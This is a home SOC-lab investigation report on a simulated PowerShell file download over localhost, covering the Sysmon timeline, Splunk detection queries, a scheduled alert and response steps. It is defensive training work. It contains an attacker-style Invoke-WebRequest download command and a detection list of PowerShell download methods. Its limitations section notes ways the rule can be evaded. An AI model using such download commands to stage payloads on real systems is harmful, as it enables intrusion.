# Investigation Report 02: PowerShell File Download

- **Project:** Silent Breach (home SOC lab)
- **Date of activity:** 24 December 2026, times in IST
- **Host / user:** SOC-LAB-W11 / LabUser
- **Activity type:** Authorised, locally generated simulation
- **Analyst:** Taraka Divya Ketha

## 1. Summary
A child PowerShell process used `Invoke-WebRequest` to download `update.txt` from a web server on the same machine (127.0.0.1:8080) into the Downloads folder. The file was harmless text and was not executed. The scheduled alert fired.

## 2. Scenario
Stage 2 of the Silent Breach storyline: after running code, an intruder brings a file onto the machine. A Python `http.server` bound to localhost stood in for the attacker's server.

```
powershell.exe -NoProfile -Command "Invoke-WebRequest -Uri http://127.0.0.1:8080/update.txt -OutFile $env:USERPROFILE\Downloads\update.txt -UseBasicParsing; Start-Sleep -Seconds 15"
```

`Start-Sleep` keeps the process open briefly after the download.

## 3. Timeline
ProcessGuid: `{601125dd-3978-6b2d-2271-010000006600}`

| Time | Source | Detail |
|---|---|---|
| 20:55:44.941 | Sysmon ID 1 | powershell.exe created; parent powershell.exe |
| 20:55:45.028 | Sysmon ID 11 | `__PSScriptPolicyTest_*.ps1` created in Temp |
| 20:55:45.029 | Sysmon ID 11 | `__PSScriptPolicyTest_*.psm1` created in Temp |
| 20:55:45 | Web server log | `GET /update.txt` returned 200 |
| 20:55:45.447 | Sysmon ID 11 | `%USERPROFILE%\Downloads\update.txt` created |
| 20:55:46.884 | Sysmon ID 3 | Connection to 127.0.0.1:8080 |
| 20:56:00.501 | Sysmon ID 5 | powershell.exe ended |
| 21:05:01 | Splunk | Alert triggered (Medium) |

## 4. Analysis
- The command line shows the source URL and destination path.
- The server log, network event and file creation event all support the download.
- The network event is timestamped after the file creation. I rely on the server log for when the request was served.
- The parent is an interactive PowerShell window, matching how the test was launched.
- The `__PSScriptPolicyTest_` files are normally created by PowerShell's script policy check and are not the payload.
- In earlier runs without the pause, I found no Event ID 3 for the process I checked, although network logging was enabled for powershell.exe. The cause is not confirmed.

## 5. Investigation and detection
Search used to find download processes without knowing the file name:

```
index=silent_breach EventID=1 Image="*\\powershell.exe" CommandLine="*Invoke-WebRequest*"
| table _time Image CommandLine ParentImage ProcessGuid User
```

Alert **SB - PowerShell File Download**:

```
index=silent_breach EventID=1 (Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
(CommandLine="*Invoke-WebRequest*" OR CommandLine="*iwr *" OR CommandLine="*DownloadString*" OR CommandLine="*DownloadFile*" OR CommandLine="*Start-BitsTransfer*")
| table _time host User ParentImage CommandLine ProcessGuid
```

Schedule: cron `*/5 * * * *`, searching from 10 to 5 minutes ago; triggers when results are greater than 0; adds to Triggered Alerts.

| Test | Expected | Result |
|---|---|---|
| `Get-Date` (logged by Sysmon) | No match | No match |
| Download command | One match | One match |
| Scheduled alert | Fires | Fired at 21:05:01 |

## 6. MITRE ATT&CK
| Technique | Name | Note |
|---|---|---|
| T1059.001 | PowerShell | Command execution |
| T1105 | Ingress Tool Transfer | Simulated over localhost |

## 7. Verdict
**True positive for the detection, benign activity.** The rule matched the behaviour it was written for, and the activity was my own authorised test.

## 8. Response if this were unplanned
1. Confirm with the user whether they ran the command.
2. Isolate the host if they did not.
3. Hash and analyse the downloaded file without running it.
4. Block the source address or domain.
5. Check for execution of the file and the same URL on other hosts.

## 9. Limitations
- The rule matches command-line text only, so it can miss encoded commands, commands typed into an open PowerShell window, `curl.exe` and other tools.
- Legitimate admin scripts that download files will also match.
- Localhost traffic does not reproduce a real external connection (no DNS or IP reputation).

## 10. Evidence

| ID | Shows | Screenshot |
|---|---|---|
| E1 | Lab services and Python version | [E1](../evidence/report-02/S2-01_lab_check.png) |
| E2 | Web server started on localhost | [E2](../evidence/report-02/S2-02_server_started.png) |
| E3 | Benign `Get-Date` command logged | [E3](../evidence/report-02/S2-04_benign_logged.png) |
| E4 | Detection does not match the benign command | [E4](../evidence/report-02/S2-05_benign_no_match.png) |
| E5 | Download command executed | [E5](../evidence/report-02/S2-06_download_command.png) |
| E6 | Server request log (status 200) | [E6](../evidence/report-02/S2-07_server_request_log.png) |
| E7 | Process creation | [E7](../evidence/report-02/S2-08_process_creation.png) |
| E8 | Network connection to 127.0.0.1:8080 | [E8](../evidence/report-02/S2-09_network_event.png) |
| E9 | Full process timeline | [E9](../evidence/report-02/S2-10_timeline.png) |
| E10 | Detection result | [E10](../evidence/report-02/S2-11_detection_results.png) |
| E11 | Alert configuration | [E11](../evidence/report-02/S2-12_alert_config.png) |
| E12 | Alert triggered | [E12](../evidence/report-02/S2-13_alert_triggered.png) |
